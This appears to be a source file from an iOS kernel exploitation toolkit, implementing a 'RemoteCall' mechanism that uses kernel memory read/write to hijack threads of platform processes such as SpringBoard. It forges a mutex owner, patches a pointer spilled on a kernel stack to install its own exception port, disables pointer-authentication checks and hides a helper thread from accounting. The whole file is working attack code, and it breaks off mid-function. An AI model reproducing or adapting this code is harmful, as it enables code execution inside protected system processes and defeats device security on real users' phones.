// Legacy RemoteCall path used by the bundled Demo.

#import <Foundation/Foundation.h>
#import "remotecall.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "demo_target.h"
#import "bulk_session_lease.h"
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <pthread.h>
#import <dlfcn.h>
#import <stdatomic.h>
#import <string.h>
#import <stdlib.h>
#import <ptrauth.h>

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} rc_thread_state64;

#define RC_EXCEPTION_MSG_SIZE   0x160
#define RC_EXCEPTION_REPLY_SIZE 0x13c

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    rc_thread_state64 threadState;
    uint64_t padding[2];
} rc_exception_message;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    rc_thread_state64 threadState;
} __attribute__((packed)) rc_exception_reply;

static mach_port_t rc_create_exception_port(void)
{
    mach_port_options_t options = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl   = { .mpl_qlimit = 0 }
    };
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] mach_port_construct failed kr=%#x (%s)", kr,
              mach_error_string(kr));
        return MACH_PORT_NULL;
    }
    return port;
}

static void rc_reply_with_state(rc_exception_message *exc,
                                rc_thread_state64 *state)
{
    uint8_t replyBuf[RC_EXCEPTION_REPLY_SIZE] = {0};
    rc_exception_reply *reply = (rc_exception_reply *)replyBuf;
    reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size = RC_EXCEPTION_REPLY_SIZE;
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port = MACH_PORT_NULL;
    reply->Head.msgh_id = exc->Head.msgh_id + 100;
    reply->NDR = exc->NDR;
    reply->RetCode = 0;
    reply->flavor = ARM_THREAD_STATE64;
    reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->threadState, state, sizeof(rc_thread_state64));
    kern_return_t kr = mach_msg((mach_msg_header_t *)replyBuf, MACH_SEND_MSG,
                                RC_EXCEPTION_REPLY_SIZE, 0, MACH_PORT_NULL,
                                MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] exception reply failed kr=%#x (%s)", kr,
              mach_error_string(kr));
    }
}

static uint64_t rc_unpac_ptr(uint64_t v)
{
    if (!v) return 0;
    // The kernel VA space is 39-bit wide: bits 63..39 are sign extension in
    // the clear, and the ptrauth discriminator replaces them after signing.
    // A signed kstackptr can read back as
    // 0x0fc4eb676d48bf30, whose 40-bit mask lands outside any canonical
    // range while the 39-bit form 0xffffffe76d48bf30 is a 16K-aligned
    // saved-state block.  Keep bits 38..0 and sign-extend bit 38.
    return (v & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

static uint64_t rc_callable_address(uint64_t value)
{
#if __has_feature(ptrauth_calls)
    return (uint64_t)(uintptr_t)ptrauth_strip(
        (void *)(uintptr_t)value, ptrauth_key_function_pointer);
#else
    return value;
#endif
}

// ---------------------------------------------------------------------------
// RemoteCall core for the resolved legacy layout.
//
// Mechanism:
//  1. A suspended syscall thread is pointed at thread_set_exception_ports()
//     with a suspended dummy thread as its argument.  The dummy's lck_mtx
//     owner field is set to this thread's ctid first, so the kernel blocks
//     inside thread_set_exception_ports_internal() *after* it fetched
//     tro = get_thread_ro(dummy) into a stack local.
//  2. The tro local on the syscall thread's kernel stack is overwritten with
//     the target thread's tro.  Releasing the mutex lets the kernel install
//     our exception port into the target's thread_ro through its own,
//     authorized zalloc_ro path.
//  3. A guard AST is injected into the target thread (mach_exc_info + ast).
//     The non-fatal EXC_GUARD is delivered to our port, giving us the
//     thread's state.  Every reply goes through thread_set_state, which
//     re-signs the JOP hash, so we never patch the saved state directly.
//  4. The thread is parked on an unmapped PC; every remote call consumes the
//     parked fault, runs the function, and re-parks the thread on the return
//     fault.  Finally the original state restores the thread.
// ---------------------------------------------------------------------------

// These names keep the ported RemoteCall code compact. Every value comes
// from the live layout that RCDemoResolveTarget proved before this path runs.
#define RC_LAYOUT               (RCDemoCurrentLayout())
#define RC_TASK_THREADS         (RC_LAYOUT->task_threads)
#define RC_TASK_EXC_GUARD       (RC_LAYOUT->task_exc_guard)
#define RC_THREAD_CHAIN         (RC_LAYOUT->thread_task_threads)
#define RC_THREAD_T_TRO         (RC_LAYOUT->thread_t_tro)
#define RC_THREAD_MUTEX_DATA    (RC_LAYOUT->thread_mutex_lck_mtx_data)
#define RC_THREAD_CTID          (RC_LAYOUT->thread_ctid)
#define RC_TRO_TASK             (RC_LAYOUT->thread_ro_task)
#define RC_TRO_EXC_ACTIONS      (RC_LAYOUT->thread_ro_exc_actions)
#define RC_THREAD_AST           (RC_LAYOUT->thread_ast)
#define RC_THREAD_EXC_OSREASON  (RC_LAYOUT->thread_mach_exc_os_reason)
#define RC_THREAD_EXC_CODE      (RC_LAYOUT->thread_mach_exc_code)
#define RC_THREAD_EXC_SUBCODE   (RC_LAYOUT->thread_mach_exc_subcode)
// machine_thread_create stores bit 0 when the task disables user JOP.
// The four bytes after arm_machine_flags are alignment padding before
// machine.contextData. With the bit set,
// machine_thread_state_convert_{to,from}_user take the early NO_PTRAUTH
// return and exception-reply states are applied without authenticating
// pc/lr with the target's process JOP key -- required for platform tasks
// such as SpringBoard, whose key a userland signer cannot reproduce.
#define RC_THREAD_MACHINE_FLAGS (RC_LAYOUT->thread_machine_flags)
#define RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP 0x1
// thread->options is a uint16_t at the resolved byte offset.
// TH_IN_MACH_EXCEPTION makes thread_set_state_allowed deny a cross-task
// state change on a platform target and emit a *fatal* MACH_PORT guard
// (reason 12, kGUARD_EXC_THREAD_SET_STATE class) -- that is what killed
// SpringBoard on the first signed-state attempts.  exception_deliver sets
// the bit when it delivers and clears it on exit, so clearing it on the
// parked target before each reply is the sanctioned fast path the kernel
// itself takes for same-task handlers.  It is a bit-CLEAR, so it needs the
// exact zero store, not the max carrier.
#define RC_THREAD_OPTIONS (RC_LAYOUT->thread_options)
#define RC_TH_IN_MACH_EXCEPTION 0x8000
#define RC_TH_OPT_IDLE_THREAD 0x80

#define RC_AST_MACH_EXCEPTION       0x1000
#define RC_OS_REASON_GUARD          23
#define RC_GUARD_TYPE_MACH_PORT     0x1
// > MAX_OPTIONAL_kGUARD_EXC_CODE: never fatal, even if the task has
// TASK_EXC_GUARD_MP_FATAL set (that bit is only honored for reasons that are
// not "always non-fatal").
#define RC_GUARD_EXC_NON_FATAL      0x00100000
// 13432 mach-port guard flags (verified in mach_port_guard_ast):
// MP_DELIVER=bit4, MP_ONCE=bit5, MP_CORPSE=bit6, MP_FATAL=bit7.
#define RC_TASK_EXC_GUARD_MP_DELIVER 0x10

#define RC_EA_STRIDE      0x20
#define RC_EA_PORT        0x00
#define RC_EA_FLAVOR      0x08
#define RC_EA_BEHAVIOR    0x0c
#define RC_EXC_GUARD_TYPE           12
#define RC_EXC_BAD_ACCESS_TYPE      1
#define RC_FAKE_LR                  0x401
#define RC_EXC_BEHAVIOR             (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define RC_INSTALL_MASK             (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_ARITHMETIC | EXC_MASK_BREAKPOINT)
#define RC_LOCK_RELEASE             0x40000000     // lck_mtx: NEEDS_WAKEUP, owner 0

// pthread private API used to build suspended threads.
extern int pthread_create_suspended_np(pthread_t * __restrict,
    const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

// Kernel pointer shape accepted for reads reached from validated live objects.
// This range check does not prove that memory is mapped, so arbitrary stack or
// structure words must not be dereferenced after only this check.
static BOOL rc_kptr_ok(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL rc_read_safe(uint64_t va, void *out, size_t len)
{
    if (!rc_kptr_ok(va) || !rc_kptr_ok(va + len - 1)) return NO;
    return kreadbuf(va, out, len) == 0;
}

static uint64_t rc64_safe(uint64_t va)
{
    uint64_t v = 0;
    rc_read_safe(va, &v, 8);
    return v;
}

static uint32_t rc32_safe(uint64_t va)
{
    uint32_t v = 0;
    rc_read_safe(va, &v, 4);
    return v;
}

// Disable user JOP on a target thread. Platform tasks have
// task->disable_user_jop clear, so their exception-reply state is PAC-signed
// with a per-task JOP key that userland cannot reproduce.  The kernel's
// conversion path instead honours a raw state once the target thread's
// machine flags carry ARM_MACHINE_THREAD_DISABLE_USER_JOP (bit 0 at
// thread+0x100): machine_thread_state_convert_from_user then returns
// KERN_SUCCESS with NO_PTRAUTH and no authentication, which is exactly what
// a RemoteCall park/reply needs.
//
// The write goes through the H12 max carrier, whose value must have both
// 32-bit lanes nonzero (a 0x17 value with a zero high lane was rejected,
// leaving the target unchanged, while the same qword with a nonzero high
// lane stored).  The high lane of the qword at thread+0x100 is the four
// padding bytes before machine.contextData; setting it to 1 is never read
// and makes the value acceptable.  This is a direct max store (no transient
// zero), so a rejected write leaves the thread untouched.
static BOOL rc_target_disable_user_jop(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q, 8)) {
        NSLog(@"[rc] jop: flags read failed thread=%#llx", thread);
        return NO;
    }
    uint32_t flags = (uint32_t)q;
    uint32_t pad = (uint32_t)(q >> 32);
    NSLog(@"[rc] jop: thread=%#llx flags=%#x pad=%#x", thread, flags, pad);
    if (flags & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP) {
        NSLog(@"[rc] jop: already disabled");
        return YES;
    }
    if (krw_uses_socket_carrier()) {
        uint32_t newFlags = flags | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP;
        int rs = krw_kwritebuf(thread + RC_THREAD_MACHINE_FLAGS,
                               &newFlags, sizeof(newFlags));
        uint32_t verifyFlags = rc32_safe(thread + RC_THREAD_MACHINE_FLAGS);
        BOOL okSocket = (rs == KRWStatusOK) &&
            (verifyFlags & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
        NSLog(@"[rc] jop(socket): r=%d flags_now=%#x ok=%d",
              rs, verifyFlags, okSocket);
        return okSocket;
    }
    uint64_t desired = (1ULL << 32) |
        (uint64_t)(flags | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    int r = krw_kmax64(thread + RC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q2, 8);
    uint32_t flags2 = (uint32_t)q2;
    BOOL ok = (r == 0) && readOK &&
        (flags2 & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    NSLog(@"[rc] jop: kmax r=%d flags_now=%#x pad_now=%#x ok=%d", r, flags2,
          readOK ? (uint32_t)(q2 >> 32) : 0, ok);
    return ok;
}

// Clear TH_IN_MACH_EXCEPTION on a thread parked in one of our exception
// sessions.  Without this, the exception reply's thread_set_state_allowed
// takes the cross-task branch (current task is ours, target is SpringBoard),
// emits a fatal kGUARD_EXC_THREAD_SET_STATE guard and kills the target.
// The bit is bit 15 of the uint16_t options at thread+0xc8; the qword there
// also holds wake_active/at_safe_point/sched_saved_run_weight, all of which
// are transient scheduling state of a thread blocked on a port.
//
// The native zero graph on this H12 device republishes parser residue
// instead of zero (observed 0x1c01a at this address), so a plain zero64 is
// not an exact clear.  write64ExactAtAddress(addr, 0) takes the H12 direct
// zero branch and stores zero through the prepared exact-scratch graph.
// After a true zero, a max store of [padding=1][options] is exact under
// either a 64-bit or per-lane carrier.  We only require the bit to be clear
// before replying; restoring the other option bits is best effort.
static BOOL rc_target_clear_in_mach_exception(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_OPTIONS, &q, 8)) {
        NSLog(@"[rc] tss: options read failed thread=%#llx", thread);
        return NO;
    }
    if (!(q & RC_TH_IN_MACH_EXCEPTION)) return YES;
    if (krw_uses_socket_carrier()) {
        uint64_t cleared = q & ~(uint64_t)RC_TH_IN_MACH_EXCEPTION;
        int rs = krw_kwrite64_exact(thread + RC_THREAD_OPTIONS, cleared);
        uint64_t qNow = 0;
        BOOL readOK = rc_read_safe(thread + RC_THREAD_OPTIONS, &qNow, 8);
        BOOL okSocket = (rs == KRWStatusOK) && readOK &&
            !(qNow & RC_TH_IN_MACH_EXCEPTION);
        if (!okSocket) {
            NSLog(@"[rc] tss(socket): clear failed q=%#llx r=%d now=%#llx",
                  q, rs, qNow);
        }
        return okSocket;
    }
    uint64_t desiredOptions = q & 0xffffULL & ~(uint64_t)RC_TH_IN_MACH_EXCEPTION;
    int r0 = krw_kwrite64_exact(thread + RC_THREAD_OPTIONS, 0);
    uint64_t q1 = 0;
    BOOL read1 = rc_read_safe(thread + RC_THREAD_OPTIONS, &q1, 8);
    if (r0 != 0 || !read1 || (q1 & RC_TH_IN_MACH_EXCEPTION)) {
        NSLog(@"[rc] tss: exact zero failed q=%#llx r=%d now=%#llx", q, r0, q1);
        return NO;
    }
    int r1 = krw_kmax64(thread + RC_THREAD_OPTIONS,
                        (1ULL << 32) | desiredOptions);
    uint64_t q2 = 0;
    BOOL read2 = rc_read_safe(thread + RC_THREAD_OPTIONS, &q2, 8);
    BOOL ok = read2 && !(q2 & RC_TH_IN_MACH_EXCEPTION);
    NSLog(@"[rc] tss: options %#llx zero r=%d -> %#llx max r=%d -> %#llx "
          "want=%#llx ok=%d", q, r0, q1, r1, q2, desiredOptions, ok);
    return ok;
}

// Trusted-provenance reads (the pointer comes from a validated kobject or
// thread struct): plain kread after the canonical range check, no page-table
// walk.  kvtophys-gated reads are reserved for untrusted pointers.
static uint64_t rc64_fast(uint64_t va)
{
    if (!rc_kptr_ok(va)) return 0;
    return kread64(va);
}

static uint64_t rc_tro_of(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t tro = rc64_fast(thread + RC_THREAD_T_TRO);
    if (!rc_kptr_ok(tro)) return 0;
    if (rc64_fast(tro) != thread) return 0;
    return tro;
}

// Resolve a thread port name in our own task to its kernel thread struct.
static uint64_t rc_thread_by_port(mach_port_t port)
{
    uint64_t thr = task_get_ipc_port_kobject(task_self(), port);
    return rc_tro_of(thr) ? thr : 0;
}

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    pthread_t pthread;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} rc_mutex_wake;

enum {
    RC_WAKE_STARTING,
    RC_WAKE_READY,
    RC_WAKE_RUN,
    RC_WAKE_DONE,
    RC_WAKE_CANCEL,
    RC_WAKE_CANCELLED,
};

static void *rc_mutex_wake_thread(void *raw)
{
    rc_mutex_wake *wake = raw;
    atomic_store_explicit(&wake->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&wake->phase, RC_WAKE_READY, memory_order_release);
    int phase = RC_WAKE_READY;
    while (phase == RC_WAKE_READY) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&wake->phase, memory_order_acquire);
    }
    if (phase == RC_WAKE_RUN) {
        kern_return_t result = thread_set_exception_ports(
            wake->dummyThread, 0, wake->exceptionPort,
            RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
        atomic_store_explicit(&wake->result, result, memory_order_relaxed);
        atomic_store_explicit(&wake->phase, RC_WAKE_DONE,
                              memory_order_release);
    } else {
        atomic_store_explicit(&wake->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&wake->phase, RC_WAKE_CANCELLED,
                              memory_order_release);
    }
    return NULL;
}

static void rc_mutex_wake_destroy(rc_mutex_wake *wake)
{
    if (!wake) return;
    pthread_join(wake->pthread, NULL);
    mach_port_t port = atomic_load_explicit(&wake->threadPort,
                                            memory_order_relaxed);
    if (MACH_PORT_VALID(port)) mach_port_deallocate(mach_task_self(), port);
    free(wake);
}

static rc_mutex_wake *rc_mutex_wake_start(mach_port_t dummyThread,
                                           mach_port_t exceptionPort,
                                           uint32_t *ownerCtid)
{
    rc_mutex_wake *wake = calloc(1, sizeof(*wake));
    if (!wake) return NULL;
    wake->dummyThread = dummyThread;
    wake->exceptionPort = exceptionPort;
    if (pthread_create(&wake->pthread, NULL, rc_mutex_wake_thread, wake)) {
        free(wake);
        return NULL;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wake->phase, memory_order_acquire) ==
            RC_WAKE_READY) break;
        usleep(10000);
    }
    mach_port_t port = atomic_load_explicit(&wake->threadPort,
                                            memory_order_acquire);
    uint64_t thread = MACH_PORT_VALID(port) ? rc_thread_by_port(port) : 0;
    uint32_t ctid = thread ? rc32_safe(thread + RC_THREAD_CTID) : 0;
    if (!thread || !ctid || ctid >= RC_LOCK_RELEASE) {
        atomic_store_explicit(&wake->phase, RC_WAKE_CANCEL,
                              memory_order_release);
        rc_mutex_wake_destroy(wake);
        return NULL;
    }
    *ownerCtid = ctid;
    return wake;
}

static void rc_mutex_wake_cancel(rc_mutex_wake *wake)
{
    if (!wake) return;
    atomic_store_explicit(&wake->phase, RC_WAKE_CANCEL,
                          memory_order_release);
    rc_mutex_wake_destroy(wake);
}

static kern_return_t rc_mutex_wake_issue(rc_mutex_wake *wake)
{
    if (!wake || atomic_load_explicit(&wake->phase, memory_order_acquire) !=
        RC_WAKE_READY) return KERN_FAILURE;
    atomic_store_explicit(&wake->phase, RC_WAKE_RUN, memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&wake->phase, memory_order_acquire) ==
            RC_WAKE_DONE) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&wake->phase, memory_order_acquire) !=
        RC_WAKE_DONE) return KERN_OPERATION_TIMED_OUT;
    kern_return_t result = atomic_load_explicit(&wake->result,
                                                memory_order_relaxed);
    rc_mutex_wake_destroy(wake);
    return result;
}

static uint64_t rc_proc_by_name(const char *name)
{
    pid_t pid = RCDemoPIDForName(name);
    uint64_t proc = 0;
    NSString *error = nil;
    if (pid <= 1 || !RCDemoResolveProcByPID(pid, &proc, &error)) {
        NSLog(@"[rc] proc: %s lookup failed: %@", name,
              error ?: @"process was not found");
        return 0;
    }
    return proc;
}

static int rc_task_threads2(uint64_t task, uint64_t *out, int max)
{
    uint64_t head = task + RC_TASK_THREADS;
    uint64_t cur = rc64_fast(head);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != head; i++) {
        if (!rc_kptr_ok(cur)) break;
        uint64_t tro = rc_tro_of(cur);
        if (tro && rc64_fast(tro + RC_TRO_TASK) == task) {
            if (count < max) out[count++] = cur;
        }
        uint64_t next = rc64_fast(cur + RC_THREAD_CHAIN);
        if (next == cur) break;
        cur = next;
    }
    return count;
}

// The field is written on the first context switch, so it reads zero while
// the pthread is suspended. The live layout supplies the byte offset. The
// stored pointer is signed, and rc_unpac_ptr recovers its 39-bit address.
static uint64_t rc_stack_saved_state(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t rawv = 0;
    for (int attempt = 0; attempt < 80; attempt++) {
        rawv = rc64_fast(thread + RC_LAYOUT->thread_machine_kstackptr);
        if (rawv) break;
        usleep(25000);
    }
    uint64_t unp = rc_unpac_ptr(rawv);
    NSLog(@"[rc] install: kstackptr raw=%#llx unp=%#llx off=%#x", rawv, unp,
          (uint32_t)(unp & 0x3fff));
    if (!unp || (unp & 7)) return 0;
    uint64_t top = unp >> 32;
    if (top < 0xffffff80 || top > 0xfffffff0) return 0;
    return unp;
}

// The blocked frame contains a pointer copied from the dummy thread. Compare
// it only with pointers read from that thread's validated t_tro field. A stack
// word can have a kernel-shaped bit pattern without naming mapped memory, so
// dereferencing an untrusted candidate can panic the device.
static BOOL rc_same_kernel_pointer(uint64_t candidate, uint64_t trusted)
{
    return candidate && trusted &&
        rc_unpac_ptr(candidate) == rc_unpac_ptr(trusted);
}

static BOOL rc_matches_dummy_tro(uint64_t candidate, uint64_t initialTro,
                                 uint64_t currentTro)
{
    return rc_same_kernel_pointer(candidate, initialTro) ||
        rc_same_kernel_pointer(candidate, currentTro);
}

static uint64_t rc_find_spilled_tro(uint64_t kstack, uint64_t initialTro,
                                    uint64_t currentTro,
                                    uint64_t *savedTro)
{
    uint64_t sp = rc_unpac_ptr(rc64_safe(kstack +
        RC_LAYOUT->arm_kernel_saved_state_sp));
    uint64_t wantedLR = RC_LAYOUT->tro_lock_return;
    int32_t spillFromFP = RC_LAYOUT->tro_spill_from_fp;
    const uint64_t stackSize = 0x4000;
    uint64_t stackBase = kstack & ~(stackSize - 1);
    uint64_t stackEnd = stackBase + stackSize;
    if (!rc_kptr_ok(sp) || !rc_kptr_ok(stackEnd - 1) || sp < stackBase ||
        sp >= kstack || kstack >= stackEnd || (sp & 7) || (kstack & 7)) {
        return 0;
    }
    size_t size = (size_t)(stackEnd - sp);
    if (size < 0x80 || size > stackSize) return 0;

    // The scheduler does not guarantee a complete linked FP chain. Search the
    // assigned 16,384-byte kernel stack from saved SP to its exclusive end for
    // the exact post-lock return address. kstack points inside the allocation
    // at the saved context, so stopping there can omit the allocation's final
    // bytes. The return word is at FP+8, and the decoded signed byte offset
    // selects X27's spill within the same mapped range.
    uint8_t *bytes = malloc(size);
    if (!bytes || kreadbuf(sp, bytes, size) != 0) {
        free(bytes);
        return 0;
    }
    uint64_t returnSlot = 0;
    uint64_t pointerSlot = 0;
    uint64_t returnValue = 0;
    uint64_t pointerValue = 0;
    unsigned returnMatches = 0;
    unsigned pointerMatches = 0;
    for (size_t offset = 0; offset + 8 <= size; offset += 8) {
        uint64_t value = 0;
        memcpy(&value, bytes + offset, sizeof(value));
        if (rc_matches_dummy_tro(value, initialTro, currentTro)) {
            pointerSlot = sp + offset;
            pointerValue = value;
            ++pointerMatches;
        }
        if (offset < 8 || rc_unpac_ptr(value) != wantedLR) continue;
        uint64_t fp = sp + offset - 8;
        uint64_t slot = (uint64_t)((int64_t)fp + spillFromFP);
        if (slot < sp || slot + 8 > stackEnd || (slot & 7)) continue;
        uint64_t spilled = 0;
        memcpy(&spilled, bytes + (size_t)(slot - sp), sizeof(spilled));
        if (!rc_kptr_ok(rc_unpac_ptr(spilled))) continue;
        returnSlot = slot;
        returnValue = spilled;
        ++returnMatches;
    }
    free(bytes);
    NSLog(@"[rc] install: stack sp=%#llx end=%#llx bytes=%zu returns=%u "
          "pointers=%u", sp, stackEnd, size, returnMatches, pointerMatches);
    if (returnMatches == 1) {
        *savedTro = returnValue;
        return returnSlot;
    }
    if (returnMatches == 0 && pointerMatches == 1) {
        *savedTro = pointerValue;
        return pointerSlot;
    }
    return 0;
}

// Power accounting skips an idle thread before taking its internal mutex.
// The suspended dummy never runs, so this bit is safe for its process lifetime
// and prevents system monitors from joining the forged-mutex wait.
static BOOL rc_hide_dummy_from_accounting(uint64_t thread)
{
    uint64_t address = thread + RC_THREAD_OPTIONS;
    for (unsigned attempt = 0; attempt < 4; ++attempt) {
        uint64_t options = rc64_safe(address);
        if (options & RC_TH_OPT_IDLE_THREAD) return YES;
        int status = krw_uses_socket_carrier() ?
            krw_kwrite64_exact(address, options | RC_TH_OPT_IDLE_THREAD) :
            krw_kmax64(address, options | RC_TH_OPT_IDLE_THREAD);
        uint64_t readback = rc64_safe(address);
        NSLog(@"[rc] install: dummy idle r=%d options=%#llx", status,
              readback);
        if (status == KRWStatusOK &&
            (readback & RC_TH_OPT_IDLE_THREAD)) return YES;
    }
    return NO;
}

static BOOL rc_patch_slot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro)
{
    NSLog(@"[rc] install: patch slot=%#llx old=%#llx new=%#llx", slot, dummyTro,
          targetTro);
    int r = krw_kwrite64_exact(slot, targetTro);
    NSLog(@"[rc] install: x27 exact r=%d", r);
    if (r != 0 || rc64_safe(slot) != targetTro) {
        // Put the needle back so a released thread never resumes with a bad
        // thread_ro pointer.
        int rr = krw_kwrite64_exact(slot, dummyTro);
        NSLog(@"[rc] install: x27 restore r=%d", rr);
        return NO;
    }
    return YES;
}

// Defined in the session section.
static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs);
static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state);

// Set when a blocked syscall thread could not be released: further installs
// in this process would corrupt kernel lock state and a process exit while
// the fake-owned mutex still has a waiter can hang the system.
static int g_rcSessionUnsafe = 0;

BOOL rc_session_unsafe(void)
{
    return g_rcSessionUnsafe != 0;
}

// Run the trojan install.  Returns YES when the target tro's actions were
// verified to point at exPort.
static BOOL rc_install_actions(uint64_t targetThread, uint64_t targetTro,
                               mach_port_t exPort)
{
    if (g_rcSessionUnsafe) {
        NSLog(@"[rc] install: refusing, previous session left unsafe state");
        return NO;
    }
    void *dummyFn = dlsym(RTLD_DEFAULT, "getpid");
    void *callFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void *exitFn = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!dummyFn || !callFn || !exitFn) return NO;

    // --- resolve the dummy thread (its tro is the needle) ------------------
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL,
            (void *(*)(void *))dummyFn, NULL) != 0) return NO;
    mach_port_t dummyPort = pthread_mach_thread_np(dummyPt);
    uint64_t dummyThread = rc_thread_by_port(dummyPort);
    if (!dummyThread) {
        NSLog(@"[rc] install: cannot resolve dummy thread");
        return NO;
    }
    uint64_t dummyTro = rc64_fast(dummyThread + RC_THREAD_T_TRO);
    uint64_t mutexQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    uint32_t mutexData = (uint32_t)mutexQword;
    uint32_t mutexTail = (uint32_t)(mutexQword >> 32);
    NSLog(@"[rc] install: dummy=%#llx tro=%#llx mutex=%#x tail=%#x",
          dummyThread, dummyTro, mutexData, mutexTail);
    if (!dummyTro || mutexData != 0 || mutexTail != 0) {
        NSLog(@"[rc] install: dummy state not usable");
        return NO;
    }
    if (!rc_hide_dummy_from_accounting(dummyThread)) return NO;

    const BOOL useSocket = krw_uses_socket_carrier();
    const uint64_t wantedPortObj = exPort ?
        rc_unpac_ptr(task_get_ipc_port_object(task_self(), exPort)) : 0;
    if (exPort != MACH_PORT_NULL && !rc_kptr_ok(wantedPortObj)) {
        NSLog(@"[rc] install: failed to resolve wanted ipc_port object");
        return NO;
    }
    usleep(useSocket ? 60000 : 250000);

    // --- create the syscall thread; its stack is read after it blocks ------
    pthread_t callPt = NULL;
    if (pthread_create_suspended_np(&callPt, NULL,
            (void *(*)(void *))callFn, NULL) != 0) return NO;
    mach_port_t callPort = pthread_mach_thread_np(callPt);
    uint64_t callThread = rc_thread_by_port(callPort);
    if (!callThread) {
        NSLog(@"[rc] install: cannot resolve call thread");
        pthread_cancel(callPt);
        return NO;
    }
    NSLog(@"[rc] install: call thread=%#llx (stack read post-block)",
          callThread);
    arm_thread_state64_t callState = {0};
    mach_msg_type_number_t callStateCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t stateKr = thread_get_state(callPort, ARM_THREAD_STATE64,
        (thread_state_t)&callState, &callStateCount);
    if (stateKr != KERN_SUCCESS) {
        pthread_cancel(callPt);
        return NO;
    }
    // The caller supplies these function pointers. Apple's helpers preserve
    // the suspended thread's user diversifier and sign PC and LR for that
    // thread before thread_set_state consumes them.
    arm_thread_state64_set_pc_fptr(callState, callFn);
    arm_thread_state64_set_lr_fptr(callState, exitFn);
    callState.__x[0] = dummyPort;
    callState.__x[1] = RC_INSTALL_MASK;
    callState.__x[2] = exPort;
    callState.__x[3] = RC_EXC_BEHAVIOR;
    callState.__x[4] = ARM_THREAD_STATE64;
    stateKr = thread_set_state(callPort, ARM_THREAD_STATE64,
        (thread_state_t)&callState, ARM_THREAD_STATE64_COUNT);
    if (stateKr != KERN_SUCCESS) {
        pthread_cancel(callPt);
        return NO;
    }
    usleep(useSocket ? 60000 : 250000);

    // The recorded owner must be the same thread that performs the real
    // lock/unlock wake. Keep a dedicated owner in a user-space loop while the
    // controller reads and patches the blocked helper.
    uint32_t ownerCtid = 0;
    rc_mutex_wake *wake = rc_mutex_wake_start(dummyPort, exPort, &ownerCtid);
    if (!wake) {
        NSLog(@"[rc] install: dedicated wake thread failed");
        pthread_cancel(callPt);
        return NO;
    }
    NSLog(@"[rc] install: dedicated owner ctid=%u", ownerCtid);

    // --- arm the block: dummy mutex looks owned by our live thread ---------
    int mr = useSocket ?
        krw_kwrite64_exact(dummyThread + RC_THREAD_MUTEX_DATA,
                           (uint64_t)ownerCtid) :
        krw_kmax64(dummyThread + RC_THREAD_MUTEX_DATA, (uint64_t)ownerCtid);
    uint32_t mutexNow = rc32_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    NSLog(@"[rc] install: block write r=%d mutex=%#x", mr, mutexNow);
